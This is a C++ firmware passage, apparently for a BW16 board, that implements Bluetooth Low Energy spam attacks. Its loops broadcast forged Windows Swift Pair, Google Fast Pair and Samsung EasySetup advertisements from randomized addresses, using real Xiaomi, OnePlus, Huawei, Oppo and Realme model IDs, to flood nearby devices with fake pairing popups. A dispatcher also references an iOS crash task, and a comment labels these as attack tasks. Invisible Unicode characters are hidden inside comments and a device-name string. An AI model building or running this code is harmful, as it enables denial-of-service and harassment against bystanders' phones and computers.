    unsigned long currentDelay = std::max(20UL, (unsigned long)getBlePopupDelay() / 2); // 优化：减少延迟时间
    while (millis() - start < currentDelay) { 
      if (handleBlePopupDelayLoop(title, lastDisplayUpdate)) break;
      delay(5); // 优化：从10ms减少到5ms
    }
  }
  performCompleteBleCleanup();
}

// 占位页面：显示提示文本，任意键返回
void blePlaceholderPage() {
  while (true) {
    display.clearDisplay();
    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    u8g2_for_adafruit_gfx.setFont(MINI_FONT_WQY12);
    const char* msg = "关注永雏塔菲喵";
    int w = u8g2_for_adafruit_gfx.getUTF8Width(msg);
    int x = (display.width() - w) / 2; if (x < 0) x = 0;
    int y = (display.height() / 2) + 4; // 基线微调
    u8g2_for_adafruit_gfx.setCursor(x, y);
    u8g2_for_adafruit_gfx.print(msg);
    display.display();
    // 任意键退出
    if (digitalRead(BTN_BACK) == LOW || digitalRead(BTN_OK) == LOW || digitalRead(BTN_UP) == LOW || digitalRead(BTN_DOWN) == LOW) { delay(200); break; }
    delay(10);
  }
}

// W󠅧󠅧󠅧󠄞󠇖󠆇󠆐󠇕󠆀󠅽󠄞󠅤󠅟󠅠indows Swift Pair popup (simplified)
void blePopupStart_WindowsSwiftPair() {
  const char* title = "[Windows Swift Pair]";
  drawBlePopupDisplay(title);

  bleEnsureInitAndParams();

  const char* names[] = {"www.无名.top","ごとう ひとり","いじちにじか","やまだ リョウ","きた いくよ","因幡めぐる","Ciallo～(∠・ω< )⌒☆"};
  const size_t nameCount = sizeof(names)/sizeof(names[0]);
  unsigned long lastDisplayUpdate = 0;

  while (true) {
    if (handleBlePopupMainLoop(title, lastDisplayUpdate)) break;
    
    BLE.configAdvert()->stopAdv();

    uint8_t rnd[6]; le_gen_rand_addr(GAP_RAND_ADDR_NON_RESOLVABLE, rnd); le_set_rand_addr(rnd);

    const char* nm = names[(size_t)random(0, (int)nameCount)];
    size_t nlen = strlen(nm); if (nlen > 20) nlen = 20;

    // Build Manufacturer S󠅗󠅙󠅤󠅘󠅥󠅒󠄞󠅓󠅟󠅝󠄟󠄶󠅜󠅩󠅙󠅞󠅗󠄹󠅓󠅕󠅩󠅩󠅔󠅣󠄟󠄲󠅇󠄡󠄦󠄝󠅄󠅟󠅟󠅜󠅣pecific: Company ID 0x0006 (Micro󠅗󠅙󠅤󠅘󠅥󠅒󠄞󠅓󠅟󠅝󠄟󠄶󠅜󠅩󠅙󠅞󠅗󠄹󠅓󠅕󠅩󠅩󠅔󠅣󠄟󠄲󠅇󠄡󠄦󠄝󠅄󠅟󠅟󠅜󠅣soft)
    uint8_t buf[31];
    uint8_t L = (uint8_t)(1 + 2 + 3 + nlen);
    if (L > 0x1F) L = 0x1F;
    buf[0] = L; buf[1] = 0xFF; buf[2] = 0x06; buf[3] = 0x00; buf[4]=0x03; buf[5]=0x00; buf[6]=0x80;
    memcpy(&buf[7], nm, nlen);

    BLEAdvertData adv; adv.addData(buf, (uint8_t)(L+1));
    BLE.configAdvert()->setAdvData(adv);
    BLE.configAdvert()->setScanRspData(adv);
    BLE.configAdvert()->updateAdvertParams();
    BLE.configAdvert()->startAdv();

    // 使用󠅧󠅧󠅧󠄞󠇖󠆇󠆐󠇕󠆀󠅽󠄞󠅤󠅟󠅠标准的延时循环，支持速率控制按键
    unsigned long start = millis();
    unsigned long currentDelay = std::max(20UL, (unsigned long)getBlePopupDelay() / 2); // 优化：减少延迟时间
    while (millis() - start < currentDelay) { 
      if (handleBlePopupDelayLoop(title, lastDisplayUpdate)) break;
      delay(5); // 优化：从10ms减少到5ms
    }
  }
  performCompleteBleCleanup();
}

// Android Fast Pair (simplified)
void blePopupStart_AndroidFastPair() {
  const char* title = "[Android Fast Pair]";
  drawBlePopupDisplay(title);

  bleEnsureInitAndParams();
  unsigned long lastDisplayUpdate = 0;
  while (true) {
    if (handleBlePopupMainLoop(title, lastDisplayUpdate)) break;
    
    BLE.configAdvert()->stopAdv();
    uint8_t rnd[6]; le_gen_rand_addr(GAP_RAND_ADDR_NON_RESOLVABLE, rnd); le_set_rand_addr(rnd);
    // Service Data UUID FE2C + random model id
    uint8_t sd[8] = {6,0x16,0x2C,0xFE,(uint8_t)random(0,256),(uint8_t)random(0,256),(uint8_t)random(0,256)};
    BLEAdvertData adv; adv.addData(sd, 7);
    BLE.configAdvert()->setAdvData(adv);
    BLE.configAdvert()->setScanRspData(adv);
    BLE.configAdvert()->updateAdvertParams();
    BLE.configAdvert()->startAdv();
    
    unsigned long start = millis();
    unsigned long currentDelay = std::max(20UL, (unsigned long)getBlePopupDelay() / 2); // 优化：减少延迟时间
    while (millis() - start < currentDelay) { 
      if (handleBlePopupDelayLoop(title, lastDisplayUpdate)) break;
      delay(5); // 优化：从10ms减少到5ms
    }
  }
  performCompleteBleCleanup();
}

// Extended BLE popup start functions (ported from backup, adapted to current style)

void blePopupStart_SamsungEasySetup() {
  const char* title = "[三星 EasySetup]";
  drawBlePopupDisplay(title);

  bleEnsureInitAndParams();

  const char* names[] = {"Gal󠅗󠅙󠅤󠅘󠅥󠅒󠄞󠅓󠅟󠅝󠄟󠄶󠅜󠅩󠅙󠅞󠅗󠄹󠅓󠅕󠅩󠅩󠅔󠅣󠄟󠄲󠅇󠄡󠄦󠄝󠅄󠅟󠅟󠅜󠅣axy Buds","Galaxy Buds2","Galaxy Buds Pro","Galaxy Watch"};
  const size_t nameCount = sizeof(names)/sizeof(names[0]);
  unsigned long lastDisplayUpdate = 0;

  while (true) {
    if (handleBlePopupMainLoop(title, lastDisplayUpdate)) break;
    
    BLE.configAdvert()->stopAdv();

    // Use non-resolvable random address to avoid caching issues
    uint8_t rnd[6]; le_gen_rand_addr(GAP_RAND_ADDR_NON_RESOLVABLE, rnd); le_set_rand_addr(rnd);

    BLEAdvertData adv;
    // Add flags first (LE General Discoverable + BR/EDR Not Supported)
    adv.addFlags(GAP_ADTYPE_FLAGS_LIMITED | GAP_ADTYPE_FLAGS_BREDR_NOT_SUPPORTED);

    // Manufacturer Specific (Samsung = 0x0075)
    // Minimal plausible EasySetup beacon payload (preamble + random bytes)
    const char* nm = names[(size_t)random(0,(int)nameCount)];

    uint8_t payload[12];
    // Example preamble bytes
    payload[0] = 0x01; // scenario/type
    payload[1] = 0x00; // flags
    payload[2] = 0x00; // reserved
    payload[3] = 0x00; // reserved
    // random bytes to vary frame
    for (int i=4;i<12;i++) payload[i] = (uint8_t)random(0,256);

    // Build AD structure: len = 1(type)+2(company)+payload_len
    const uint8_t payload_len = sizeof(payload);
    const uint8_t L = (uint8_t)(1 + 2 + payload_len);
    uint8_t mfg[1 + 1 + 2 + sizeof(payload)];
    mfg[0] = L; mfg[1] = 0xFF; // Manufacturer Specific
    mfg[2] = 0x75; mfg[3] = 0x00; // Samsung company ID (LSB first)
    memcpy(&mfg[4], payload, payload_len);
    adv.addData(mfg, sizeof(mfg));

    // Put device name into scan response
    BLEAdvertData scan;
    scan.addCompleteName(nm);

    BLE.configAdvert()->setAdvData(adv);
    BLE.configAdvert()->setScanRspData(scan);
    BLE.configAdvert()->updateAdvertParams();
    BLE.configAdvert()->startAdv();

    unsigned long start = millis();
    unsigned long currentDelay = std::max(20UL, (unsigned long)getBlePopupDelay() / 2); // 优化：减少延迟时间
    while (millis() - start < currentDelay) { 
      if (handleBlePopupDelayLoop(title, lastDisplayUpdate)) break;
      delay(5); // 优化：从10ms减少到5ms
    }
  }
  performCompleteBleCleanup();
}

void blePopupStart_XiaomiFastPair() {
  const char* title = "[小米/红米 快速配对]";
  drawBlePopupDisplay(title);

  bleEnsureInitAndParams();

  // Xiaomi/Redmi Model IDs (3-byte Fast Pair Model IDs)
  const uint8_t xiaomiModels[][3] = {
    {0x8E,0x61,0xC1}, // Redmi Buds 4 lite (8E61C1)
    {0x6C,0x52,0x1F}  // Redmi Buds 4 Active (6C521F)
  };
  const size_t modelCount = sizeof(xiaomiModels)/sizeof(xiaomiModels[0]);
  unsigned long lastDisplayUpdate = 0;

  while (true) {
    if (handleBlePopupMainLoop(title, lastDisplayUpdate)) break;

    BLE.configAdvert()->stopAdv();

    // Randomize advertiser address (non-resolvable)
    uint8_t rnd[6]; le_gen_rand_addr(GAP_RAND_ADDR_NON_RESOLVABLE, rnd); le_set_rand_addr(rnd);

    BLEAdvertData adv;
    // Flags
    adv.addFlags(GAP_ADTYPE_FLAGS_LIMITED | GAP_ADTYPE_FLAGS_BREDR_NOT_SUPPORTED);

    // 1) Service UUID List (16-bit) -> FE2C (Google Fast Pair)
    uint8_t suuid[4];
    suuid[0] = 3;      // length of (type + 2-byte UUID)
    suuid[1] = 0x03;   // Complete List of 16-bit Service Class UUIDs
    suuid[2] = 0x2C;   // UUID LSB
    suuid[3] = 0xFE;   // UUID MSB
    adv.addData(suuid, sizeof(suuid));

    // 2) Service Data (UUID FE2C + Model ID)
    const uint8_t* mid = xiaomiModels[(size_t)random(0,(int)modelCount)];
    uint8_t sdata[8];
    sdata[0] = 6;      // length of (type + 2-byte UUID + 3-byte model)
    sdata[1] = 0x16;   // Service Data - 16-bit UUID
    sdata[2] = 0x2C;   // UUID LSB
    sdata[3] = 0xFE;   // UUID MSB
    sdata[4] = mid[0]; // Model ID byte 2
    sdata[5] = mid[1]; // Model ID byte 1
    sdata[6] = mid[2]; // Model ID byte 0
    adv.addData(sdata, 7);

    // 3) Tx Power (optional)
    int8_t txp = (int8_t)((random(0, 121)) - 100); // -100..+20
    uint8_t txpSeg[4];
    txpSeg[0] = 2;       // length of (type + 1-byte power)
    txpSeg[1] = 0x0A;    // Tx Power Level
    txpSeg[2] = (uint8_t)txp;
    adv.addData(txpSeg, 3);

    BLE.configAdvert()->setAdvData(adv);
    BLE.configAdvert()->setScanRspData(adv);
    BLE.configAdvert()->updateAdvertParams();
    BLE.configAdvert()->startAdv();

    unsigned long start = millis();
    unsigned long currentDelay = std::max(20UL, (unsigned long)getBlePopupDelay() / 2); // 优化：减少延迟时间
    while (millis() - start < currentDelay) { 
      if (handleBlePopupDelayLoop(title, lastDisplayUpdate)) break;
      delay(5); // 优化：从10ms减少到5ms
    }
  }
  performCompleteBleCleanup();
}

static void blePopupShowFastPairInfo() {
  display.clearDisplay();
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  const char* l1 = "由于谷歌的协议更新";
  const char* l2 = "仅对部分旧版安卓有效";
  const char* l3 = "可用于安卓版本<12";
  const char* l4 = "且支持快速配对的设备";
  int w1 = u8g2_for_adafruit_gfx.getUTF8Width(l1); int x1 = (display.width()-w1)/2; if (x1<0) x1=0;
  int w2 = u8g2_for_adafruit_gfx.getUTF8Width(l2); int x2 = (display.width()-w2)/2; if (x2<0) x2=0;
  int w3 = u8g2_for_adafruit_gfx.getUTF8Width(l3); int x3 = (display.width()-w3)/2; if (x3<0) x3=0;
  int w4 = u8g2_for_adafruit_gfx.getUTF8Width(l4); int x4 = (display.width()-w4)/2; if (x4<0) x4=0;
  u8g2_for_adafruit_gfx.setCursor(x1, 20); u8g2_for_adafruit_gfx.print(l1);
  u8g2_for_adafruit_gfx.setCursor(x2, 32); u8g2_for_adafruit_gfx.print(l2);
  u8g2_for_adafruit_gfx.setCursor(x3, 44); u8g2_for_adafruit_gfx.print(l3);
  u8g2_for_adafruit_gfx.setCursor(x4, 56); u8g2_for_adafruit_gfx.print(l4);
  display.display();
  while (true) { if (digitalRead(BTN_BACK) == LOW || digitalRead(BTN_OK) == LOW) { delay(200); break; } delay(10);} 
}

void blePopupStart_OnePlusFastPair() {
  const char* title = "[一加 快速配对]";
  drawBlePopupDisplay(title);

  bleEnsureInitAndParams();

  const uint8_t models[][3] = {
    {0x8A,0x7A,0x95}, // OnePlus Watch 2
    {0x1E,0xC1,0x11}
  };
  const size_t count = sizeof(models)/sizeof(models[0]);
  unsigned long lastDisplayUpdate = 0;

  while (true) {
    if (handleBlePopupMainLoop(title, lastDisplayUpdate)) break;
    
    BLE.configAdvert()->stopAdv();
    uint8_t rnd[6]; le_gen_rand_addr(GAP_RAND_ADDR_NON_RESOLVABLE, rnd); le_set_rand_addr(rnd);

    BLEAdvertData adv; adv.addFlags(GAP_ADTYPE_FLAGS_LIMITED | GAP_ADTYPE_FLAGS_BREDR_NOT_SUPPORTED);
    uint8_t suuid[4] = {3, 0x03, 0x2C, 0xFE}; adv.addData(suuid, sizeof(suuid));
    const uint8_t* mid = models[(size_t)random(0,(int)count)];
    uint8_t sdata[8] = {6, 0x16, 0x2C, 0xFE, mid[0], mid[1], mid[2]}; adv.addData(sdata, 7);
    int8_t txp = (int8_t)((random(0,121)) - 100); uint8_t txBuf[3]={2,0x0A,(uint8_t)txp}; adv.addData(txBuf,3);

    BLE.configAdvert()->setAdvData(adv);
    BLE.configAdvert()->setScanRspData(adv);
    BLE.configAdvert()->updateAdvertParams();
    BLE.configAdvert()->startAdv();

    unsigned long start = millis();
    unsigned long currentDelay = std::max(20UL, (unsigned long)getBlePopupDelay() / 2); // 优化：减少延迟时间
    while (millis() - start < currentDelay) { 
      if (handleBlePopupDelayLoop(title, lastDisplayUpdate)) break;
      delay(5); // 优化：从10ms减少到5ms
    }
  }
  performCompleteBleCleanup();
}

void blePopupStart_HuaweiFastPair() {
  const char* title = "[华为 快速配对]";
  drawBlePopupDisplay(title);

  bleEnsureInitAndParams();

  const uint8_t models[][3] = {
    {0x20,0x22,0x08}
  };
  const size_t count = sizeof(models)/sizeof(models[0]);
  unsigned long lastDisplayUpdate = 0;

  while (true) {
    if (handleBlePopupMainLoop(title, lastDisplayUpdate)) break;
    
    BLE.configAdvert()->stopAdv();
    uint8_t rnd[6]; le_gen_rand_addr(GAP_RAND_ADDR_NON_RESOLVABLE, rnd); le_set_rand_addr(rnd);

    BLEAdvertData adv; adv.addFlags(GAP_ADTYPE_FLAGS_LIMITED | GAP_ADTYPE_FLAGS_BREDR_NOT_SUPPORTED);
    uint8_t suuid[4] = {3, 0x03, 0x2C, 0xFE}; adv.addData(suuid, sizeof(suuid));
    const uint8_t* mid = models[(size_t)random(0,(int)count)];
    uint8_t sdata[8] = {6, 0x16, 0x2C, 0xFE, mid[0], mid[1], mid[2]}; adv.addData(sdata, 7);
    int8_t txp = (int8_t)((random(0,121)) - 100); uint8_t txBuf[3]={2,0x0A,(uint8_t)txp}; adv.addData(txBuf,3);

    BLE.configAdvert()->setAdvData(adv);
    BLE.configAdvert()->setScanRspData(adv);
    BLE.configAdvert()->updateAdvertParams();
    BLE.configAdvert()->startAdv();

    unsigned long start = millis();
    unsigned long currentDelay = std::max(20UL, (unsigned long)getBlePopupDelay() / 2); // 优化：减少延迟时间
    while (millis() - start < currentDelay) { 
      if (handleBlePopupDelayLoop(title, lastDisplayUpdate)) break;
      delay(5); // 优化：从10ms减少到5ms
    }
  }
  performCompleteBleCleanup();
}

void blePopupStart_OppoFastPair() {
  const char* title = "[OPPO 快速配对]";
  drawBlePopupDisplay(title);

  bleEnsureInitAndParams();

  const uint8_t models[][3] = {
    {0xCA,0x4D,0xE1},
    {0x92,0x16,0x3A}
  };
  const size_t count = sizeof(models)/sizeof(models[0]);
  unsigned long lastDisplayUpdate = 0;

  while (true) {
    if (handleBlePopupMainLoop(title, lastDisplayUpdate)) break;
    
    BLE.configAdvert()->stopAdv();
    uint8_t rnd[6]; le_gen_rand_addr(GAP_RAND_ADDR_NON_RESOLVABLE, rnd); le_set_rand_addr(rnd);

    BLEAdvertData adv; adv.addFlags(GAP_ADTYPE_FLAGS_LIMITED | GAP_ADTYPE_FLAGS_BREDR_NOT_SUPPORTED);
    uint8_t suuid[4] = {3, 0x03, 0x2C, 0xFE}; adv.addData(suuid, sizeof(suuid));
    const uint8_t* mid = models[(size_t)random(0,(int)count)];
    uint8_t sdata[8] = {6, 0x16, 0x2C, 0xFE, mid[0], mid[1], mid[2]}; adv.addData(sdata, 7);
    int8_t txp = (int8_t)((random(0,121)) - 100); uint8_t txBuf[3]={2,0x0A,(uint8_t)txp}; adv.addData(txBuf,3);

    BLE.configAdvert()->setAdvData(adv);
    BLE.configAdvert()->setScanRspData(adv);
    BLE.configAdvert()->updateAdvertParams();
    BLE.configAdvert()->startAdv();

    unsigned long start = millis();
    unsigned long currentDelay = std::max(20UL, (unsigned long)getBlePopupDelay() / 2); // 优化：减少延迟时间
    while (millis() - start < currentDelay) { 
      if (handleBlePopupDelayLoop(title, lastDisplayUpdate)) break;
      delay(5); // 优化：从10ms减少到5ms
    }
  }
  performCompleteBleCleanup();
}

void blePopupStart_RealmeFastPair() {
  const char* title = "[realme 快速配对]";
  drawBlePopupDisplay(title);

  bleEnsureInitAndParams();

  const uint8_t models[][3] = {
    {0xD5,0xC6,0xCE},
    {0x8C,0xD1,0x0F},
    {0x8C,0x6B,0x6A}
  };
  const size_t count = sizeof(models)/sizeof(models[0]);
  unsigned long lastDisplayUpdate = 0;

  while (true) {
    if (handleBlePopupMainLoop(title, lastDisplayUpdate)) break;
    
    BLE.configAdvert()->stopAdv();
    uint8_t rnd[6]; le_gen_rand_addr(GAP_RAND_ADDR_NON_RESOLVABLE, rnd); le_set_rand_addr(rnd);

    BLEAdvertData adv; adv.addFlags(GAP_ADTYPE_FLAGS_LIMITED | GAP_ADTYPE_FLAGS_BREDR_NOT_SUPPORTED);
    uint8_t suuid[4] = {3, 0x03, 0x2C, 0xFE}; adv.addData(suuid, sizeof(suuid));
    const uint8_t* mid = models[(size_t)random(0,(int)count)];
    uint8_t sdata[8] = {6, 0x16, 0x2C, 0xFE, mid[0], mid[1], mid[2]}; adv.addData(sdata, 7);
    int8_t txp = (int8_t)((random(0,121)) - 100); uint8_t txBuf[3]={2,0x0A,(uint8_t)txp}; adv.addData(txBuf,3);

    BLE.configAdvert()->setAdvData(adv);
    BLE.configAdvert()->setScanRspData(adv);
    BLE.configAdvert()->updateAdvertParams();
    BLE.configAdvert()->startAdv();

    unsigned long start = millis();
    unsigned long currentDelay = (unsigned long)getBlePopupDelay();
    while (millis() - start < currentDelay) {
      if (handleBlePopupDelayLoop(title, lastDisplayUpdate)) break;
      delay(10); 
    }
  }
  performCompleteBleCleanup();
}

// ===== WebUI 入口：按编号启动 BLE 任务 =====
// kind: 0=头戴测试；1..7=信标类别(Apple/Xiaomi/Huawei/Google/Mixed/Misc/Toy)；
//       100..110=弹窗类型(iOS, iOSAction, iOS17Crash, Windows, Samsung, Google, Xiaomi, OnePlus, Huawei, Oppo, Realme)
void bleStartWebTask(int kind) {
  if (kind == 0) { bleHeadsetTest(); return; }
  if (kind >= 1 && kind <= 7) {
    switch (kind) {
      case 1: bleBeaconBroadcast(BLE_CATEGORY_APPLE); break;
      case 2: bleBeaconBroadcast(BLE_CATEGORY_XIAOMI); break;
      case 3: bleBeaconBroadcast(BLE_CATEGORY_HUAWEI); break;
      case 4: bleBeaconBroadcast(BLE_CATEGORY_GOOGLE); break;
      case 5: bleBeaconBroadcast(BLE_CATEGORY_MIXED); break;
      case 6: bleBeaconBroadcast(BLE_CATEGORY_MISC); break;
      case 7: bleBeaconBroadcast(BLE_CATEGORY_TOY); break;
    }
    return;
  }
  switch (kind) {
    case 100: blePopupStart_iOS(); break;
    case 101: blePopupStart_iOSActionModal(); break;
    case 102: blePopupStart_iOS17Crash(); break;
    case 103: blePopupStart_WindowsSwiftPair(); break;
    case 104: blePopupStart_SamsungEasySetup(); break;
    case 105: blePopupStart_AndroidFastPair(); break;
    case 106: blePopupStart_XiaomiFastPair(); break;
    case 107: blePopupStart_OnePlusFastPair(); break;
    case 108: blePopupStart_HuaweiFastPair(); break;
    case 109: blePopupStart_OppoFastPair(); break;
    case 110: blePopupStart_RealmeFastPair(); break;
    default: break;
  }
}

// ===== WebUI：通过 BLE 设备名广播本机 IP =====
// 设备名形如 BW16-192.168.x.x，同一局域网设备扫描 BLE 即可看到 WebUI 访问地址
#if WEBUI_BLE_IP_ADV
static bool s_bleIpAdvInited = false;
static bool s_bleIpAdvReconfig = true;
static String s_bleIpAdvCurrentIp = "";

// 根据 GAP 状态安全配置并启动广播，避免在广播尚未停止时调用 le_adv_start 返回 INVALID_STATE
static void bleIpAdvTick() {
  if (!s_bleIpAdvInited || !g_bleIpAdvActive) return;
  if (s_bleIpAdvCurrentIp.length() == 0) return;
  if (g_activeWebTask == WTASK_BLE || g_pendingWebTask == WTASK_BLE) return;

  T_GAP_DEV_STATE st;
  memset(&st, 0, sizeof(st));
  if (le_get_gap_param(GAP_PARAM_DEV_STATE, &st) != GAP_CAUSE_SUCCESS) return;
  if (st.gap_init_state != GAP_INIT_STATE_STACK_READY) return;

  // 广播使用白名单连接策略（空白名单）忽略连接请求；这里兜底处理意外连接
  if (BLE.connected(0)) {
    le_disconnect(0);
    return;
  }

  if (st.gap_adv_state == GAP_ADV_STATE_START || st.gap_adv_state == GAP_ADV_STATE_STOP) {
    return; // 等待 GAP 状态迁移完成
  }
  if (st.gap_adv_state == GAP_ADV_STATE_ADVERTISING) {
    if (!s_bleIpAdvReconfig) return; // 已在稳定广播
    le_adv_stop(); // 需要重新写入参数/数据时先停止，待 IDLE 后启动
    return;
  }

  // GAP_ADV_STATE_IDLE：写入完整广播参数并启动
  String name = String("BW16-") + s_bleIpAdvCurrentIp;
  uint8_t advData[31];
  uint8_t rspData[31];
  int nlen = name.length();
  if (nlen > 26) nlen = 26; // 留出 Flags 与长度/类型字段，确保不超过 31 字节
  int p = 0;
  advData[p++] = 2;
  advData[p++] = GAP_ADTYPE_FLAGS;
  advData[p++] = GAP_ADTYPE_FLAGS_GENERAL | GAP_ADTYPE_FLAGS_BREDR_NOT_SUPPORTED;
  advData[p++] = (uint8_t)(nlen + 1);
  advData[p++] = GAP_ADTYPE_LOCAL_NAME_COMPLETE;
  memcpy(advData + p, name.c_str(), nlen);
  p += nlen;
  int advLen = p;
  int q = 0;
  rspData[q++] = (uint8_t)(nlen + 1);
  rspData[q++] = GAP_ADTYPE_LOCAL_NAME_COMPLETE;
  memcpy(rspData + q, name.c_str(), nlen);
  q += nlen;
  int rspLen = q;

  uint8_t evtType = GAP_ADTYPE_ADV_IND;
  uint8_t dirType = GAP_REMOTE_ADDR_LE_PUBLIC;
  uint8_t dirAddr[6] = {0};
  uint8_t chMap = GAP_ADVCHAN_ALL;
  // 对任意设备响应扫描请求，但只接受白名单内的连接请求（白名单为空 => 忽略连接）
  uint8_t filterPolicy = GAP_ADV_FILTER_WHITE_LIST_CONN;
  uint16_t intMin = 160; // 100ms (0.625ms/step)
  uint16_t intMax = 240; // 150ms

  le_adv_set_param(GAP_PARAM_ADV_EVENT_TYPE, sizeof(evtType), &evtType);
  le_adv_set_param(GAP_PARAM_ADV_DIRECT_ADDR_TYPE, sizeof(dirType), &dirType);
  le_adv_set_param(GAP_PARAM_ADV_DIRECT_ADDR, sizeof(dirAddr), dirAddr);
  le_adv_set_param(GAP_PARAM_ADV_CHANNEL_MAP, sizeof(chMap), &chMap);
  le_adv_set_param(GAP_PARAM_ADV_FILTER_POLICY, sizeof(filterPolicy), &filterPolicy);
  le_adv_set_param(GAP_PARAM_ADV_INTERVAL_MIN, sizeof(intMin), &intMin);
  le_adv_set_param(GAP_PARAM_ADV_INTERVAL_MAX, sizeof(intMax), &intMax);
  le_adv_set_param(GAP_PARAM_ADV_DATA, (uint8_t)advLen, advData);
  le_adv_set_param(GAP_PARAM_SCAN_RSP_DATA, (uint8_t)rspLen, rspData);

  T_GAP_CAUSE cause = le_adv_start();
  static int failCount = 0;
  if (cause == GAP_CAUSE_SUCCESS) {
    s_bleIpAdvReconfig = false;
    failCount = 0;
    Serial.print("[BLE-IP] 广播已启动: ");
    Serial.println(name);
  } else {
    if (failCount < 5) {
      failCount++;
      Serial.print("[BLE-IP] 启动广播失败 cause=");
      Serial.println((int)cause);
    }
    // 保持 reconfig=true，由看门狗稍后重试
  }
}
#endif

void bleStartIpAdvertise(const String& ip) {
#if WEBUI_BLE_IP_ADV
  if (ip.length() == 0) return;
  if (!s_bleIpAdvInited) {
    Serial.print("[BLE-IP] 准备广播 IP: ");
    Serial.println(ip);
    Serial.print("[BLE-IP] free heap: ");
    Serial.println((int)os_get_free_heap_size_arduino());
    BLE.init();
    BLE.setDeviceName(String("BW16-") + ip);
    BLE.setDeviceAppearance(GAP_GATT_APPEARANCE_GENERIC_TAG);
    BLE.configAdvert()->setAdvType(GAP_ADTYPE_ADV_IND);
    BLE.configAdvert()->setMinInterval(100);
    BLE.configAdvert()->setMaxInterval(150);
    BLE.beginPeripheral();
    delay(50);
    s_bleIpAdvInited = true;
    s_bleIpAdvCurrentIp = ip;
    s_bleIpAdvReconfig = true;
  } else if (ip != s_bleIpAdvCurrentIp) {
    s_bleIpAdvCurrentIp = ip;
    s_bleIpAdvReconfig = true;
    BLE.setDeviceName(String("BW16-") + ip);
  } else {
    // IP 未变化：若广播仍在进行则保持不动；若已停止由 tick 自动重启
  }
  g_bleIpAdvActive = true;
  bleIpAdvTick();
#endif
}

// BLE 攻击任务结束后恢复 IP 设备名广播
void bleRestoreIpAdvertise() {
#if WEBUI_BLE_IP_ADV
  if (g_bleIpAdvActive && g_webUiIpStr.length() > 0) {
    s_bleIpAdvCurrentIp = g_webUiIpStr;
    s_bleIpAdvReconfig = true;
    bleIpAdvTick();
  }
#endif
}

// 由主循环周期调用：检测广播状态，停止/失败时自动恢复
void bleIpAdvWatchdog() {
#if WEBUI_BLE_IP_ADV
  if (!s_bleIpAdvInited || !g_bleIpAdvActive) return;
  if (g_activeWebTask == WTASK_BLE || g_pendingWebTask == WTASK_BLE) return;
  static unsigned long lastCheck = 0;
  unsigned long now = millis();
  if (now - lastCheck < 500) return;
  lastCheck = now;
  bleIpAdvTick();
#endif
}

#endif // BLE_FEATURES_H
